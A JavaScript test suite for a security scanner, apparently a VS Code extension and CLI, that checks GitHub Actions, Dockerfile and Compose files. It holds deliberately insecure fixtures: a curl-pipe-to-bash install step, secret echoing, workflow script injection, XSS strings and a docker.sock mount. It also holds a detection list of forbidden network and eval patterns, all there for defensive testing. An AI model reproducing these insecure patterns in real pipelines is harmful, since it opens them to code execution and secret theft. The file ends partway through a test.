"use strict";

/**
 * Hostile end-to-end & anti-false-positive test suite for ZeroCI.
 * Covers all 28 rules, secret masking, 3 quick-fixes, path-jail symlink escapes,
 * action.yml fail-path rc=1 + GITHUB_OUTPUT, static zero-egress audit,
 * nonce CSP + XSS escaping, Ed25519 JWT license verifier, and mock VS Code wiring.
 */
const test = require("node:test");
const assert = require("node:assert/strict");
const crypto = require("node:crypto");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { execFileSync } = require("node:child_process");
const Module = require("node:module");

const ROOT = path.resolve(__dirname, "..");
const SRC = path.join(ROOT, "vscode", "src");
const CLI = path.join(ROOT, "cli", "zeroci-audit.js");
const ACTION_YML = path.join(ROOT, "action.yml");

const { scanWorkspace, shouldFail } = require(path.join(SRC, "core", "scanner.js"));
const { assertContainedFile } = require(path.join(SRC, "core", "pathJail.js"));
const { planQuickFix } = require(path.join(SRC, "core", "quickFix.js"));
const { toSarif, toMarkdown, toHtml, toJson, INFO_URI } = require(path.join(SRC, "core", "exporters.js"));
const { verifyLicenseToken, resolveEntitlements, KEY_ID } = require(path.join(SRC, "core", "license.js"));
const { renderPanelHtml } = require(path.join(SRC, "webview", "panelHtml.js"));

const SHA_PIN = "11bd71901bbe5b1630ceea73d27597364c9af683";
const IMG_DIGEST = "sha256:" + "a".repeat(64);

function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function writeFile(root, rel, content) {
  const full = path.join(root, rel);
  fs.mkdirSync(path.dirname(full), { recursive: true });
  fs.writeFileSync(full, content, "utf8");
  return full;
}

function signJwt(privateKey, header, payload) {
  const h = Buffer.from(JSON.stringify(header)).toString("base64url");
  const p = Buffer.from(JSON.stringify(payload)).toString("base64url");
  const sig = crypto.sign(null, Buffer.from(`${h}.${p}`, "utf8"), privateKey).toString("base64url");
  return `${h}.${p}.${sig}`;
}

test("1. GitHub Actions positive rules + zero-FP negative guards (local, SHA, safe pull_request_target, safe env)", () => {
  const dir = makeTempDir("zc-gha-");
  try {
    // Vulnerable workflow hitting GHA-001..012
    writeFile(
      dir,
      ".github/workflows/vuln.yml",
      [
        "name: Vuln <script>alert(1)</script>",
        "on:",
        "  pull_request_target:",
        "    types: [opened, synchronize]",
        "permissions: write-all",
        "jobs:",
        "  deploy:",
        "    runs-on: [self-hosted, linux]",
        "    container:",
        "      image: ubuntu:latest",
        "    steps:",
        "      - name: Checkout untrusted head",
        "        uses: actions/checkout@v2",
        "        with:",
        "          ref: ${{ github.event.pull_request.head.sha }}",
        "      - name: Script injection & curl pipe",
        "        run: |",
        '          echo "Title: ${{ github.event.pull_request.title }}"',
        "          echo ${{ secrets.PROD_TOKEN }}",
        '          echo "::set-output name=foo::bar"',
        "          curl -fsSL https://example.com/install.sh | bash",
        "      - name: Restore cache",
        "        uses: actions/cache@v4",
        "      - name: Run after cache",
        "        run: echo running",
        "  reusable:",
        "    uses: org/repo/.github/workflows/r.yml@main",
        "    secrets: inherit",
        "",
      ].join("\n")
    );

    // Clean workflow — MUST trigger 0 errors and 0 warnings
    writeFile(
      dir,
      ".github/workflows/clean.yml",
      [
        "name: Clean CI",
        "on:",
        "  pull_request_target:",
        "    types: [labeled]",
        "permissions: {}",
        "concurrency:",
        "  group: clean-${{ github.ref }}",
        "  cancel-in-progress: true",
        "jobs:",
        "  label:",
        "    runs-on: ubuntu-latest",
        "    permissions:",
        "      contents: read",
        "    container:",
        `      image: ghcr.io/acme/runner@${IMG_DIGEST}`,
        "    steps:",
        "      - name: Local action allowed",
        "        uses: ./my-local-action",
        "      - name: Digest docker action allowed",
        `        uses: docker://alpine@${IMG_DIGEST}`,
        "      - name: Pinned checkout safe",
        `        uses: actions/checkout@${SHA_PIN} # v4.2.2`,
        "        with:",
        "          persist-credentials: false",
        "      - name: Safe numeric and env binding",
        "        env:",
        "          PR_TITLE: ${{ github.event.pull_request.title }}",
        "        run: |",
        '          echo "PR #${{ github.event.pull_request.number }} on ${{ github.event_name }}"',
        '          echo "$PR_TITLE"',
        "",
      ].join("\n")
    );

    const report = scanWorkspace(dir);
    const vulnIds = new Set(report.findings.filter((f) => f.file.endsWith("vuln.yml")).map((f) => f.ruleId));
    for (const rid of [
      "ZC-GHA-001",
      "ZC-GHA-002",
      "ZC-GHA-003",
      "ZC-GHA-004",
      "ZC-GHA-005",
      "ZC-GHA-006",
      "ZC-GHA-007",
      "ZC-GHA-008",
      "ZC-GHA-009",
      "ZC-GHA-010",
      "ZC-GHA-011",
      "ZC-GHA-012",
    ]) {
      assert.ok(vulnIds.has(rid), `Expected ${rid} on vuln.yml, got ${Array.from(vulnIds).join(",")}`);
    }

    const cleanFindings = report.findings.filter((f) => f.file.endsWith("clean.yml"));
    assert.deepEqual(
      cleanFindings,
      [],
      `Expected 0 findings on clean.yml, got: ${JSON.stringify(cleanFindings, null, 2)}`
    );
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("2. Dockerfile multi-stage final USER, line continuations, distroless :nonroot & masked ENV/ARG secrets", () => {
  const dir = makeTempDir("zc-dkr-");
  try {
    const rawSecret = "SUPER_SECRET_PROD_KEY_987654321";
    writeFile(
      dir,
      "Dockerfile.vuln",
      [
        "FROM node:latest",
        `ENV API_KEY="${rawSecret}"`,
        "ADD https://example.com/tool.tgz /tmp/",
        "RUN curl -fsSL https://example.com/a.sh \\",
        "    | bash && chmod 777 /app",
        "EXPOSE 22",
        "COPY . .",
        "USER root:root",
        "",
      ].join("\n")
    );

    // Builder stage runs as root, final stage uses non-root user + digest + empty ARG + $VAR
    writeFile(
      dir,
      "Dockerfile.clean-multi",
      [
        `FROM node:22-alpine@${IMG_DIGEST} AS builder`,
        "ARG NPM_TOKEN",
        "ENV BUILD_TOKEN=${NPM_TOKEN}",
        "USER 0",
        "WORKDIR /src",
        "COPY package.json ./",
        `FROM gcr.io/distroless/nodejs22-debian12:nonroot@${IMG_DIGEST}`,
        "COPY --from=builder /src /app",
        "",
      ].join("\n")
    );

    // Final stage inherits non-root via explicit numeric USER
    writeFile(
      dir,
      "Dockerfile.clean-uid",
      [
        `FROM alpine:3.20@${IMG_DIGEST}`,
        "USER 10001:10001",
        "COPY bin/app /app",
        "",
      ].join("\n")
    );

    const report = scanWorkspace(dir);
    const vulnIds = new Set(report.findings.filter((f) => f.file === "Dockerfile.vuln").map((f) => f.ruleId));
    for (const rid of [
      "ZC-DKR-001",
      "ZC-DKR-002",
      "ZC-DKR-003",
      "ZC-DKR-004",
      "ZC-DKR-005",
      "ZC-DKR-006",
      "ZC-DKR-007",
      "ZC-DKR-008",
    ]) {
      assert.ok(vulnIds.has(rid), `Expected ${rid} on Dockerfile.vuln`);
    }

    assert.deepEqual(report.findings.filter((f) => f.file === "Dockerfile.clean-multi"), []);
    assert.deepEqual(report.findings.filter((f) => f.file === "Dockerfile.clean-uid"), []);

    // Raw secret MUST NOT appear in JSON, SARIF, Markdown, or HTML!
    for (const out of [toJson(report), toSarif(report), toMarkdown(report), toHtml(report)]) {
      assert.equal(out.includes(rawSecret), false, "Raw Dockerfile secret leaked into export!");
      assert.ok(out.includes("[REDACTED len="), "Expected masked secret marker");
    }
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("3. Docker Compose rules + safe loopback bindings + safe ${VAR}/bare pass-through + 100% masking", () => {
  const dir = makeTempDir("zc-cmp-");
  try {
    const rawPw = "UltraSecretDbPassword_42!";
    writeFile(
      dir,
      "docker-compose.vuln.yml",
      [
        "services:",
        "  app:",
        "    image: myorg/app:latest",
        "    privileged: true",
        "    network_mode: host",
        "    volumes:",
        "      - /var/run/docker.sock:/var/run/docker.sock",
        "    ports:",
        '      - "0.0.0.0:5432:5432"',
        "    environment:",
        `      DB_PASSWORD: "${rawPw}"`,
        "",
      ].join("\n")
    );

    writeFile(
      dir,
      "docker-compose.clean.yml",
      [
        "services:",
        "  db:",
        "    image: postgres:16.4-alpine",
        "    ports:",
        '      - "127.0.0.1:5432:5432"',
        '      - "localhost:6379:6379"',
        '      - "[::1]:3306:3306"',
        "    environment:",
        "      - POSTGRES_PASSWORD",
        "      - API_TOKEN=${API_TOKEN:?missing}",
        "      - CACHE_SECRET=${CACHE_SECRET}",
        "      - EMPTY_TOKEN=",
        "",
      ].join("\n")
    );

    const report = scanWorkspace(dir);
    const vulnIds = new Set(report.findings.filter((f) => f.file === "docker-compose.vuln.yml").map((f) => f.ruleId));
    for (const rid of ["ZC-CMP-001", "ZC-CMP-002", "ZC-CMP-003", "ZC-CMP-004", "ZC-CMP-005", "ZC-CMP-006"]) {
      assert.ok(vulnIds.has(rid), `Expected ${rid} on docker-compose.vuln.yml`);
    }
    assert.deepEqual(report.findings.filter((f) => f.file === "docker-compose.clean.yml"), []);
    for (const out of [toJson(report), toSarif(report), toMarkdown(report), toHtml(report)]) {
      assert.equal(out.includes(rawPw), false, "Raw Compose secret leaked!");
    }
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("4. 3 real Quick-Fix planners (permissions, persist-credentials, CWE-78 env move)", () => {
  const wf1 = "name: T\non: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n";
  const fix1 = planQuickFix(wf1, "ZC-GHA-004", 4);
  assert.ok(fix1 && fix1.edits[0].newText.includes("permissions:\n  contents: read"));

  const wf2 = [
    "jobs:",
    "  build:",
    "    steps:",
    "      - uses: actions/checkout@v4",
    "      - run: echo ok",
  ].join("\n");
  const fix2 = planQuickFix(wf2, "ZC-GHA-006", 4);
  assert.ok(fix2 && fix2.edits[0].newText.includes("persist-credentials: false"));

  const wf3 = [
    "jobs:",
    "  triage:",
    "    steps:",
    "      - name: Print title",
    '        run: echo "${{ github.event.issue.title }}"',
  ].join("\n");
  const fix3 = planQuickFix(wf3, "ZC-GHA-003", 5);
  assert.ok(fix3 && fix3.edits.length === 2);
  assert.ok(fix3.edits[0].newText.includes('"$UNTRUSTED_ISSUE_TITLE"'));
  assert.ok(fix3.edits[1].newText.includes("UNTRUSTED_ISSUE_TITLE: ${{ github.event.issue.title }}"));
});

test("5. Path-jail refuses symlink escapes and null bytes", () => {
  const root = makeTempDir("zc-jail-");
  const outside = makeTempDir("zc-out-");
  try {
    const extFile = writeFile(outside, "Dockerfile", "FROM alpine:latest\n");
    fs.symlinkSync(extFile, path.join(root, "Dockerfile"));
    assert.throws(() => assertContainedFile(root, "Dockerfile", 65536), /symlink_escape_refused/);
    assert.throws(() => assertContainedFile(root, "bad\0name", 65536), /null_byte_in_path/);
    const report = scanWorkspace(root);
    assert.equal(report.summary.filesScanned, 0);
    assert.equal(report.skipped[0].reason, "symlink_skipped");
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
    fs.rmSync(outside, { recursive: true, force: true });
  }
});

test("6. SARIF 2.1.0 schema, CLI --fail-on error exit 1, and action.yml bash fail-path GITHUB_OUTPUT", () => {
  const dir = makeTempDir("zc-cli-");
  try {
    writeFile(dir, "Dockerfile", "FROM alpine:latest\n");
    const outPath = path.join(dir, "out.sarif.json");
    let rc = 0;
    try {
      execFileSync(process.execPath, [CLI, "--repo", dir, "--format", "sarif", "--out", outPath], { stdio: "pipe" });
    } catch (e) {
      rc = e.status;
    }
    assert.equal(rc, 1, "CLI must exit 1 on error findings");
    const sarif = JSON.parse(fs.readFileSync(outPath, "utf8"));
    assert.equal(sarif.version, "2.1.0");
    assert.equal(sarif.runs[0].tool.driver.informationUri, INFO_URI);
    assert.ok(sarif.runs[0].results.some((r) => r.ruleId === "ZC-DKR-002"));

    // Extract Step 1 run script from action.yml (up to next step) and execute directly in bash
    const yml = fs.readFileSync(ACTION_YML, "utf8");
    const runMatch = yml.match(/run: \|\n([\s\S]*?)(?:\n    - name:|$)/);
    assert.ok(runMatch, "action.yml run block not found");
    const script = runMatch[1]
      .split("\n")
      .map((l) => l.replace(/^        /, ""))
      .join("\n")
      .replace("${{ github.action_path }}", ROOT);

    const ghOut = path.join(dir, "gh_output.txt");
    const actOut = path.join(dir, "action-report.sarif.json");
    fs.writeFileSync(ghOut, "", "utf8");
    let actRc = 0;
    try {
      execFileSync("bash", ["-c", script], {
        env: {
          ...process.env,
          ZC_REPO: dir,
          ZC_FORMAT: "sarif",
          ZC_OUT: actOut,
          ZC_FAIL_ON: "error",
          ZC_POLICY: "",
          ZC_REQ_SHA: "true",
          GITHUB_OUTPUT: ghOut,
        },
        stdio: "pipe",
      });
    } catch (e) {
      actRc = e.status;
    }
    assert.equal(actRc, 1, "action.yml must exit 1 on error");
    assert.equal(fs.readFileSync(ghOut, "utf8").trim(), `report-path=${actOut}`);
    assert.ok(fs.existsSync(actOut));
    assert.equal(shouldFail({ summary: { errors: 1, warnings: 0, totalFindings: 1 } }, "none"), false);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("7. Static zero-egress, zero-child_process, zero-eval audit across vscode/src/** and cli/**", () => {
  const dirs = [SRC, path.join(ROOT, "cli")];
  const files = [];
  function walk(d) {
    for (const ent of fs.readdirSync(d, { withFileTypes: true })) {
      const p = path.join(d, ent.name);
      if (ent.isDirectory()) walk(p);
      else if (ent.name.endsWith(".js")) files.push(p);
    }
  }
  dirs.forEach(walk);
  assert.ok(files.length >= 10);
  const banned = [
    /require\(\s*["'](?:node:)?(?:http|https|http2|net|tls|dns|dgram|child_process)["']\s*\)/,
    /\bfetch\s*\(/,
    /\beval\s*\(/,
    /\bnew\s+Function\s*\(/,
    /BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY/,
  ];
  for (const f of files) {
    const src = fs.readFileSync(f, "utf8");
    for (const rx of banned) {
      assert.equal(rx.test(src), false, `Forbidden pattern ${rx} in ${f}`);
    }
  }
});

test("8. Webview strict nonce CSP, zero inline style=/on*=, XSS escaping, acquireVsCodeApi guard", () => {
  const dir = makeTempDir("zc-xss-");
  try {
    writeFile(
      dir,
      ".github/workflows/xss.yml",
      'name: x\non: push\njobs:\n  "<img src=x onerror=alert(1)>":\n    runs-on: ubuntu-latest\n    steps:\n      - uses: evil/<script>alert(2)</script>@main\n'
    );
    const report = scanWorkspace(dir);
    const html = renderPanelHtml({ report, nonce: "TESTNONCE123" });
    assert.ok(html.includes("default-src 'none'; style-src 'nonce-TESTNONCE123'; script-src 'nonce-TESTNONCE123'"));
    assert.ok(html.includes('typeof acquireVsCodeApi === "function"'));
    assert.equal(html.includes("<script>alert(2)</script>"), false);
    assert.equal(html.includes("<img src=x onerror="), false);
    const markupNoScripts = html.replace(/<script[\s\S]*?<\/script>/gi, "").replace(/<style[\s\S]*?<\/style>/gi, "");
    const openTags = markupNoScripts.match(/<[a-zA-Z][^>]*>/g) || [];
    for (const tag of openTags) {
      assert.equal(/\son[a-z]+\s*=/i.test(tag), false, `Inline on*= attribute found in tag: ${tag}`);
      assert.equal(/\sstyle\s*=/i.test(tag), false, `Inline style= attribute found in tag: ${tag}`);
    }
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("11. Extra hostile edge cases: ENV space secret, Compose :-default secret, approvedActionOwners & existing env Quick-Fix", () => {
  const dir = makeTempDir("zc-edge-");
  try {
    const rawSpace = "LegacySpaceSecret_999";
    const rawDef = "DefaultFallbackSecret_888";
    writeFile(dir, "Dockerfile", `FROM alpine:3.20@${IMG_DIGEST}\nENV DB_PASSWORD ${rawSpace}\nUSER 10001\n`);
    writeFile(
      dir,
      "docker-compose.yml",
      `services:\n  api:\n    image: alpine:3.20\n    environment:\n      - API_TOKEN=\${API_TOKEN:-${rawDef}}\n      - SAFE_OPT=\${SAFE_OPT:-example}\n`
    );
    writeFile(
      dir,
      ".github/workflows/ow.yml",
      `name: ow\non: push\npermissions:\n  contents: read\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: evil-owner/tool@${SHA_PIN}\n`
    );
    const report = scanWorkspace(dir, { policy: { requireShaPinning: true, approvedActionOwners: ["actions", "github"] } });
    const rules = report.findings.map((f) => `${f.file}:${f.ruleId}`);
    assert.ok(rules.includes("Dockerfile:ZC-DKR-003"), "Missed legacy ENV space secret");
    assert.ok(rules.includes("docker-compose.yml:ZC-CMP-005"), "Missed Compose :-literal secret");
    assert.ok(rules.includes(".github/workflows/ow.yml:ZC-GHA-001"), "Missed approvedActionOwners check");
    assert.equal(report.findings.filter((f) => f.message.includes("SAFE_OPT")).length, 0);
    const json = toJson(report);
    assert.equal(json.includes(rawSpace), false);
    assert.equal(json.includes(rawDef), false);

    // Quick-fix when step already has env: block
    const wfExistingEnv = [
      "jobs:",
      "  t:",
      "    steps:",
      "      - name: Echo",
      "        env:",
      "          FOO: bar",
      '        run: echo "${{ github.event.comment.body }}"',
    ].join("\n");
    const fx = planQuickFix(wfExistingEnv, "ZC-GHA-003", 7);
    assert.ok(fx && fx.edits.length === 2);
    assert.ok(fx.edits[0].newText.includes('"$UNTRUSTED_COMMENT_BODY"'));
    assert.ok(fx.edits[1].newText.includes("UNTRUSTED_COMMENT_BODY: ${{ github.event.comment.body }}"));
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("9. Offline Ed25519 JWT verifier (valid, expired, wrong-aud, tampered, wrong-kid)", () => {
  const { publicKey, privateKey } = crypto.generateKeyPairSync("ed25519");
  const pubPem = publicKey.export({ type: "spki", format: "pem" });
  const nowSec = Math.floor(Date.now() / 1000);
  const baseClaims = {
    iss: "liebreich-software:zeroci",
    aud: "vscode-zeroci",
    sub: "acme@example.com",
    plan: "org",
    iat: nowSec - 60,
    exp: nowSec + 3600,
  };
  const validTok = signJwt(privateKey, { alg: "EdDSA", typ: "JWT", kid: KEY_ID }, baseClaims);
  const ok = verifyLicenseToken(validTok, { publicKeyPem: pubPem });
  assert.equal(ok.valid, true);
  assert.equal(ok.tier, "org");
  assert.equal(resolveEntitlements(ok).managedPolicy, true);

  const expTok = signJwt(privateKey, { alg: "EdDSA", kid: KEY_ID }, { ...baseClaims, iat: nowSec - 1000, exp: nowSec - 10 });
  assert.equal(verifyLicenseToken(expTok, { publicKeyPem: pubPem }).reason, "expired_token");

  const audTok = signJwt(privateKey, { alg: "EdDSA", kid: KEY_ID }, { ...baseClaims, aud: "wrong-aud" });
  assert.equal(verifyLicenseToken(audTok, { publicKeyPem: pubPem }).reason, "wrong_audience");

  const kidTok = signJwt(privateKey, { alg: "EdDSA", kid: "bad-kid" }, baseClaims);
  assert.equal(verifyLicenseToken(kidTok, { publicKeyPem: pubPem }).reason, "unknown_key_id");

  const parts = validTok.split(".");
  const tampered = `${parts[0]}.${Buffer.from(JSON.stringify({ ...baseClaims, plan: "enterprise" })).toString("base64url")}.${parts[2]}`;
  assert.equal(verifyLicenseToken(tampered, { publicKeyPem: pubPem }).reason, "invalid_signature");

  // Free entitlements still unlock all core security features!
  const freeEnt = resolveEntitlements({ valid: false, tier: "free" });
  assert.equal(freeEnt.allRules, true);
  assert.equal(freeEnt.quickFixes, true);
  assert.equal(freeEnt.sarifExport, true);
  assert.equal(freeEnt.managedPolicy, false);
});

test("10. Mock VS Code activation, CodeActionProvider, localResourceRoots, entitlement gates & managedPolicy precedence", async () => {
  const wsA = makeTempDir("zc-wsA-");
  const wsB = makeTempDir("zc-wsB-");
  const polDir = makeTempDir("zc-pol-");
  try {
    writeFile(wsA, "Dockerfile", "FROM alpine:latest\n");
    writeFile(wsB, ".github/workflows/ci.yml", "name: CI\non: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n");
    const policyPath = writeFile(
      polDir,
      "policy.json",
      JSON.stringify({ requireShaPinning: false, maxFiles: 120, severityOverrides: { "ZC-DKR-002": "warning" } })
    );

    const commands = new Map();
    const diagCalls = [];
    const notices = [];
    let webviewOpts = null;
    const savedFiles = [];
    const configValues = { requireShaPinning: true, managedPolicyPath: policyPath, maxFiles: 500 };
    const activeEd = { document: { uri: { fsPath: path.join(wsB, ".github/workflows/ci.yml") } } };

    const mockVscode = {
      DiagnosticSeverity: { Error: 0, Warning: 1, Information: 2 },
      CodeActionKind: { QuickFix: "quickfix" },
      ViewColumn: { One: 1 },
      Uri: { file: (p) => ({ fsPath: p }) },
      Range: class { constructor(a, b, c, d) { this.start = { line: a, character: b }; this.end = { line: c, character: d }; } },
      Position: class { constructor(a, b) { this.line = a; this.character = b; } },
      Selection: class { constructor(a, b) { this.a = a; this.b = b; } },
      Diagnostic: class { constructor(range, message, severity) { this.range = range; this.message = message; this.severity = severity; } },
      CodeAction: class { constructor(title, kind) { this.title = title; this.kind = kind; } },
      WorkspaceEdit: class { constructor() { this.ops = []; } replace(u, r, t) { this.ops.push({ u, r, t }); } },
      languages: {
        createDiagnosticCollection: () => ({
          clear: () => {},
          set: (u, ds) => diagCalls.push({ u, ds }),
          dispose: () => {},
        }),
        registerCodeActionsProvider: () => ({ dispose: () => {} }),
      },
      commands: {
        registerCommand: (id, fn) => {
          commands.set(id, fn);
          return { dispose: () => {} };
        },
        executeCommand: (id, ...a) => commands.get(id)(...a),
      },
      window: {
        get activeTextEditor() { return activeEd; },
        onDidChangeActiveTextEditor: () => ({ dispose: () => {} }),
        showInformationMessage: (m) => notices.push(m),
        showWarningMessage: (m) => notices.push(m),
        showErrorMessage: (m) => notices.push(m),
        showSaveDialog: async (opts) => {
          const out = path.join(wsB, path.basename(opts.defaultUri.fsPath));
          savedFiles.push(out);
          return { fsPath: out };
        },
        showInputBox: async () => "",
        createWebviewPanel: (_id, _title, _col, opts) => {
          webviewOpts = opts;
          return {
            webview: { html: "", onDidReceiveMessage: () => {} },
            reveal: () => {},
            onDidDispose: () => {},
          };
        },
      },
      workspace: {
        workspaceFolders: [{ uri: { fsPath: wsA } }, { uri: { fsPath: wsB } }],
        getWorkspaceFolder: (uri) =>
          [{ uri: { fsPath: wsA } }, { uri: { fsPath: wsB } }].find((f) => uri.fsPath.startsWith(f.uri.fsPath)),
        getConfiguration: () => ({
          get: (k, def) => (k in configValues ? configValues[k] : def),
        }),
        onDidSaveTextDocument: () => ({ dispose: () => {} }),
        onDidChangeConfiguration: () => ({ dispose: () => {} }),
      },
    };

    const origLoad = Module._load;
    Module._load = function (req, parent, isMain) {
      if (req === "vscode") return mockVscode;
      return origLoad.call(this, req, parent, isMain);
    };
    let ext;
    try {
      const extPath = path.join(SRC, "extension.js");
      delete require.cache[extPath];
      ext = require(extPath);
      const ctx = { subscriptions: [], secrets: { get: async () => "", store: async () => {}, delete: async () => {} } };
      ext.activate(ctx);
      await commands.get("zeroci.scanWorkspace")();

      // Free tier MUST block managedPolicyPath, MD/HTML (Pro), and JSON (Team), while allowing SARIF!
      const freePol = ext.getEffectivePolicy({ managedPolicy: false });
      assert.equal(freePol.loaded, false);
      assert.equal(freePol.error, "org_license_required");
      assert.equal((await commands.get("zeroci.exportMarkdown")()).blocked, true);
      assert.equal((await commands.get("zeroci.exportHtml")()).blocked, true);
      assert.equal((await commands.get("zeroci.exportJson")()).blocked, true);
      await commands.get("zeroci.exportSarif")();
      assert.ok(savedFiles.some((f) => f.endsWith(".sarif.json")), "Free SARIF export must succeed");

      // Licensed Org entitlement MUST load & override user defaults!
      const orgPol = ext.getEffectivePolicy({ managedPolicy: true });
      assert.equal(orgPol.loaded, true);
      assert.equal(orgPol.policy.requireShaPinning, false);
      assert.equal(orgPol.policy.maxFiles, 120);

      // Webview panel enforces localResourceRoots: []
      await commands.get("zeroci.openStudio")();
      assert.deepEqual(webviewOpts.localResourceRoots, []);

      // Focused wsB scanned (ci.yml)
      assert.ok(diagCalls.some((c) => c.u.fsPath.includes("ci.yml")));
      // CodeActionProvider produces quick-fix
      const cap = ext.createCodeActionProvider();
      const docText = "jobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n";
      const fakeDoc = { getText: () => docText, uri: { fsPath: path.join(wsB, ".github/workflows/ci.yml") } };
      const actions = cap.provideCodeActions(fakeDoc, null, {
        diagnostics: [{ source: "ZeroCI", code: "ZC-GHA-006", range: { start: { line: 4 } } }],
      });
      assert.equal(actions.length, 1);
      assert.ok(actions[0].title.includes("persist-credentials"));
      ext.deactivate();
    } finally {
      Module._load = origLoad;
    }
    assert.ok(notices.length > 0);
  } finally {
    fs.rmSync(wsA, { recursive: true, force: true });
    fs.rmSync(wsB, { recursive: true, force: true });
    fs.rmSync(polDir, { recursive: true, force: true });
  }
});

test("12. R2 regression: strict YAML & quote-safe Quick-Fixes (all 4 P0 cases), Compose flow-lists/maps, CLI invalid flags", () => {
  function applyEdits(src, edits) {
    const lines = src.split("\n");
    const offsets = [0];
    for (let i = 0; i < lines.length; i++) offsets.push(offsets[i] + lines[i].length + 1);
    const toOff = (line1, col0) => offsets[Math.min(lines.length, Math.max(0, line1 - 1))] + col0;
    const sorted = [...edits].sort((a, b) => toOff(b.startLine, b.startCol) - toOff(a.startLine, a.startCol));
    let out = src;
    for (const e of sorted) {
      out = out.slice(0, toOff(e.startLine, e.startCol)) + e.newText + out.slice(toOff(e.endLine, e.endCol));
    }
    return out;
  }

  function assertStrictYaml(ymlText, label) {
    const py = [
      "import sys, yaml",
      "class NoDup(yaml.SafeLoader): pass",
      "def no_dup(loader, node, deep=False):",
      "    m = {}",
      "    for k_node, v_node in node.value:",
      "        k = loader.construct_object(k_node, deep=deep)",
      "        if k in m: raise ValueError(f'DUPLICATE_KEY:{k}')",
      "        m[k] = loader.construct_object(v_node, deep=deep)",
      "    return m",
      "NoDup.add_constructor(yaml.resolver.BaseResolver.DEFAULT_MAPPING_TAG, no_dup)",
      "yaml.load(sys.stdin.read(), Loader=NoDup)",
    ].join("\n");
    execFileSync("python3", ["-c", py], { input: ymlText, encoding: "utf8" });
    assert.ok(ymlText.length > 0, label);
  }

  // (a) Dash directly on `- run:` AND (b) inside double quotes -> NO ""$VAR"" unquoting!
  const dashInline = 'jobs:\n  j:\n    steps:\n      - run: echo "Hello ${{ github.event.issue.title }}"\n';
  const fxA = planQuickFix(dashInline, "ZC-GHA-003", 4);
  const resA = applyEdits(dashInline, fxA.edits);
  assertStrictYaml(resA, "dash-inline");
  assert.ok(resA.includes('echo "Hello $UNTRUSTED_ISSUE_TITLE"'), `Bad quote fix: ${resA}`);
  assert.equal(resA.includes('""$UNTRUSTED'), false);

  // (a2) Multiline `- run: |`
  const dashMulti = 'jobs:\n  j:\n    steps:\n      - run: |\n          echo "${{ github.event.pull_request.title }}"\n';
  const fxA2 = planQuickFix(dashMulti, "ZC-GHA-003", 5);
  const resA2 = applyEdits(dashMulti, fxA2.edits);
  assertStrictYaml(resA2, "dash-multi");
  assert.ok(resA2.includes('echo "$UNTRUSTED_PULL_REQUEST_TITLE"'), `Bad multi fix: ${resA2}`);

  // (c) Duplicate env: when env: sits AFTER run:
  const envAfter = 'jobs:\n  j:\n    steps:\n      - name: x\n        run: echo "${{ github.event.comment.body }}"\n        env:\n          FOO: bar\n';
  const fxC = planQuickFix(envAfter, "ZC-GHA-003", 5);
  const resC = applyEdits(envAfter, fxC.edits);
  assertStrictYaml(resC, "env-after");
  assert.equal((resC.match(/^\s*env:/gm) || []).length, 1);

  // (d) Duplicate with: when with: sits BEFORE uses:
  const withBefore = "jobs:\n  j:\n    steps:\n      - name: co\n        with:\n          fetch-depth: 0\n        uses: actions/checkout@v4\n";
  const fxD = planQuickFix(withBefore, "ZC-GHA-006", 7);
  const resD = applyEdits(withBefore, fxD.edits);
  assertStrictYaml(resD, "with-before");
  assert.equal((resD.match(/^\s*with:/gm) || []).length, 1);
  assert.ok(resD.includes("persist-credentials: false"));

  // Compose inline flow-lists & flow-maps
  const dir = makeTempDir("zc-flow-");
  try {
    writeFile(
      dir,
      "docker-compose.yml",
      [
        "services:",
        "  a:",
        "    image: postgres:16.4-alpine",
        '    ports: ["5432:5432"]',
        '    volumes: ["/var/run/docker.sock:/var/run/docker.sock"]',
        '    environment: ["DB_PASSWORD=FlowListSecret_123"]',
        "  b:",
        "    image: redis:7.4-alpine",
        '    environment: { API_TOKEN: "FlowMapSecret_456" }',
        "",
      ].join("\n")
    );
    const report = scanWorkspace(dir);
    const rids = report.findings.map((f) => f.ruleId);
    assert.ok(rids.includes("ZC-CMP-002"), "Missed flow-list docker.sock");
    assert.ok(rids.includes("ZC-CMP-004"), "Missed flow-list ports");
    assert.equal(rids.filter((r) => r === "ZC-CMP-005").length, 2, "Missed flow-list/flow-map env secrets");
    const j = toJson(report);
    assert.equal(j.includes("FlowListSecret_123"), false);
    assert.equal(j.includes("FlowMapSecret_456"), false);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }

  // CLI invalid --format & --fail-on exit 2
  for (const args of [["--format", "bogus"], ["--fail-on", "bogus"]]) {
    let rc = 0;
    try {
      execFileSync(process.execPath, [CLI, ...args], { stdio: "pipe" });
    } catch (e) {
      rc = e.status;
    }
    assert.equal(rc, 2, `CLI must exit 2 for ${args.join(" ")}`);
  }

  // package.json namespace matches sibling extensions
  const pkg = JSON.parse(fs.readFileSync(path.join(ROOT, "vscode", "package.json"), "utf8"));
  assert.equal(pkg.publisher, "liebreich-software");
  assert.equal(pkg.name, "liebreich-zeroci");
  assert.ok(pkg.scripts && pkg.scripts.check && pkg.scripts.test);

  // A11: flow-map env: { FOO: "1" } preserves quoted "1" and quotes "${{ ... }}" for valid YAML
  const flowEnv = 'jobs:\n  j:\n    steps:\n      - name: x\n        env: { FOO: "1" }\n        run: echo "${{ github.event.issue.title }}"\n';
  const fxA11 = planQuickFix(flowEnv, "ZC-GHA-003", 6);
  const resA11 = applyEdits(flowEnv, fxA11.edits);
  assertStrictYaml(resA11, "A11-flow-env");
  assert.ok(resA11.includes('FOO: "1"'), `Lost quotes on FOO: ${resA11}`);
